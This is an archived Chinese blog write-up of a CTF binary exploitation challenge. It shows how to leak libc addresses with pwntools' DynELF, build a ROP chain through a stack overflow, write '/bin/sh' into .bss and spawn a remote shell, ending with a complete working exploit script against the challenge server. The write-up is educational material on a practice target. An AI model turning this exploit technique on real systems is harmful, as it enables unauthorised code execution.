---
title: leak技巧以及DynELF的温习 // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/Memory-Leak-with-DynELF.html
published_at: '2017-02-14'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags: []
summary: 重新温习了一下leak技巧以及DynELF
license: 版权归原作者所有
content_hash: sha256:6b17e83b3591a92f0d8d714334930f20953c12158eadd82380f352d3d4581cd8
---

> **原文标题**：leak技巧以及DynELF的温习 // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/Memory-Leak-with-DynELF.html>
> **发布日期**：2017-02-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20170215

程序分析

一个简单的溢出，

[![](./images/01.png)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/eynelf-01.png)

read()函数的不正当使用引起的漏洞

[![](./images/02.png)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/dynelf-02.png)

我们分析汇编代码，基本可以推断出他的溢出字节是140，因为这里我们要求不提供libc，但是我没需要起shell，那么思路大概就是首先通过DynELF获取到system()的地址后，我们又通过read将“/bin/sh”写入到.bss段上，最后再调用system（.bss），执行“/bin/sh”。

# 构造Leak函数

pwntools提供的DynELF模块来进行内存搜索。关键我们需要一个leak(addr)函数。一般这种函数的构造如下。

```python
def leak(address):
    payload = 'a' * 140 + p32(writePlt) + p32(vulner) + p32(1) + p32(address) + p32(4)
    p.send(payload)
    data = p.recv(4)
    print 'address(%#x) => %s' % (address, (data or '').encode('hex'))
    return data
```

随后将这个函数作为参数再调用d = DynELF(leak, elf=ELF(‘./level2’))就可以对DynELF模块进行初始化了。然后可以通过调用system_addr = d.lookup(‘system’, ‘libc’)来得到libc.so中system()在内存中的地址。
关键的是，我们只能调用到sytem()，却不能直接起shell，我们还需要将`/bin/sh``写到BSS段

# 如何找到bss段

在蒸米的文章中，他是通过`readelf -S level2`这样的命令，找打的bss段的地址，而我比较习惯用IDA做前期的分析，所以我会用`Shift+F7`来找bss段，效果如下

[![](./images/03.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/dynelf-03.png)

.bss段是用来保存全局变量的值的，地址固定，并且可以读可写。

# 查找gadget 构造rop

执行完read()之后，调用的是**system(“/bin/sh/“)**，我们知道的是，read()的参数有三个，所以我们需要保证栈平衡，需要构造一个pop pop pop ret 的gadget，如何找到这gadget呢，正如蒸米大神说的，利用objdump，具体我们可以用如下的命令
`objdump -D level2 |cat -n |grep pop`效果如下:
[![](./images/04.webp)](https://blog-1252049492.cos.ap-hongkong.myqcloud.com/img/dynelf-04.png)

这样，我们找到这样连续的3个pop，就能构造rop了。

# 最终exp

```python
#!/usr/bin/python

from pwn import *

#context.log_level = 'debug'
#p = process("./level4.0f9cfa0b7bb6c0f9e030a5541b46e9f0")
#gdb.attach(p)
p = remote('pwn2.jarvisoj.com',9880)

vulner = 0x0804844b
readPlt = 0x08048310
writePlt = 0x08048340
bssAddr = 0x0804a024
pppr =  0x08048509

def leak(address):
    payload = 'a' * 140 + p32(writePlt) + p32(vulner) + p32(1) + p32(address) + p32(4)
    p.send(payload)
    data = p.recv(4)
    print 'address(%#x) => %s' % (address, (data or '').encode('hex'))
    return data

d = DynELF(leak, elf=ELF('./level4'))
systemAddr = d.lookup('system', 'libc')
print 'systemAddr = %#x' % (systemAddr)

payload = 'a' * 140 + p32(readPlt) + p32(pppr) + p32(0) + p32(bssAddr) + p32(8)
payload += p32(systemAddr) + p32(0xdeadbeef) + p32(bssAddr)

p.send(payload)
p.send("/bin/sh\0")
p.interactive()
```

# 参考

[原文地址](http://wooyun.bestwing.top:5000/static/drops/papers-7551.html)

EOFCHECKSUM_OK
